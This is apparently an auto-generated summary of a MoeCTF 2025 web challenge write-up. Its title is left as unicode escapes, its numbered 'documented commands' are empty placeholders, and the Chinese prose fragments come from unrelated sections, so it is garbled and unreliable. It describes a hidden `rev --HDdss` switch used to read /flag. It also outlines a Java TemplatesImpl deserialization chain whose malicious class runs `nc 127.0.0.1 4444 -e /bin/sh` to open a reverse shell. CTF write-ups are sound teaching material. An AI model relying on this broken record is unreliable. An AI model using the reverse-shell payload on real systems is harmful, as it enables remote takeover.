# u91d1\u66e6\u7384\u8f68\u00b7\u7834\u754c\u4e4b\u773c - \u7384\u5929\u5251\u5b97\u79d8\u5b9d

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A2BAFC93820F6A96`
> Repository: XDSEC/MoeCTF_2025
> Original path: writeups/CopperKoi/Web/WebWP.md
> Source: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/writeups/CopperKoi/Web/WebWP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** MoeCTF 2025
**Difficulty:** 

## Description

Public moectf 2025 write-up for u91d1\u66e6\u7384\u8f68\u00b7\u7834\u754c\u4e4b\u773c - \u7384\u5929\u5251\u5b97\u79d8\u5b9d.

## Concept

Public moectf 2025 write-up for u91d1\u66e6\u7384\u8f68\u00b7\u7834\u754c\u4e4b\u773c - \u7384\u5929\u5251\u5b97\u79d8\u5b9d.

## Objective

Reproduce the documented solution for u91d1\u66e6\u7384\u8f68\u00b7\u7834\u754c\u4e4b\u773c - \u7384\u5929\u5251\u5b97\u79d8\u5b9d and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
我们审计代码可以发现，这个神奇的 `rev` 只有参数与存储在 `0xe82` 的字符串 `--HDdss` 匹配，才会调用 `execvp` 执行下一个参数指定的命令.

于是我们 `rev --HDdss cat /flag` 即可得到 flag.

/*

我曾经尝试过的另一种解决无回显的方法，即内存马，但阅读了诸多资料仍未找到合适的内存马.

于是我们寻求 *@fifker* 的帮助找到了一个可用的内存马.

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
以及简便的提权方法.

*/

## Week 5

### **23 第二十三章 幻境迷心·皇陨星沉(大结局)**

TemplatesImpl 利用链.

我们审计代码，这里贴上关键的源码.

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
我们的序列化 dog 上传后会被 `importDogsBase64()` 反序列化并 put 进 HashMap，触发 `hashCode()` ，而 `hashCode()` 又会通过 `wagTail()` 调用我们的 payload 中名为 `methodName` 的 method 并调用它.

因为我们要打 jdk 中的 TemplatesImpl 利用链，只需要 `setField(dog, "methodName", "newTransformer");` .

接下来 `TemplatesImpl.newTransformer()` 会将 `_bytecodes` 的字节定义成一个 java 类并进行初始化.

此时我们需要让恶意类的静态初始化块 `

` 执行 `Runtime.getRuntime().exec("nc 127.0.0.1 4444 -e /bin/sh");` ，将shell反弹到我们的 rev-shell.

我们先编写恶意类 Evil.

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** 编译并编码为 base64，这样便获得了接下来要注入的 `byte[]` .

## Source

- Repository: `XDSEC/MoeCTF_2025`
- Path: `writeups/CopperKoi/Web/WebWP.md`
- Commit: `da9e708029f4666da270064c5776ddd29c61dd6f`
- URL: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/writeups/CopperKoi/Web/WebWP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
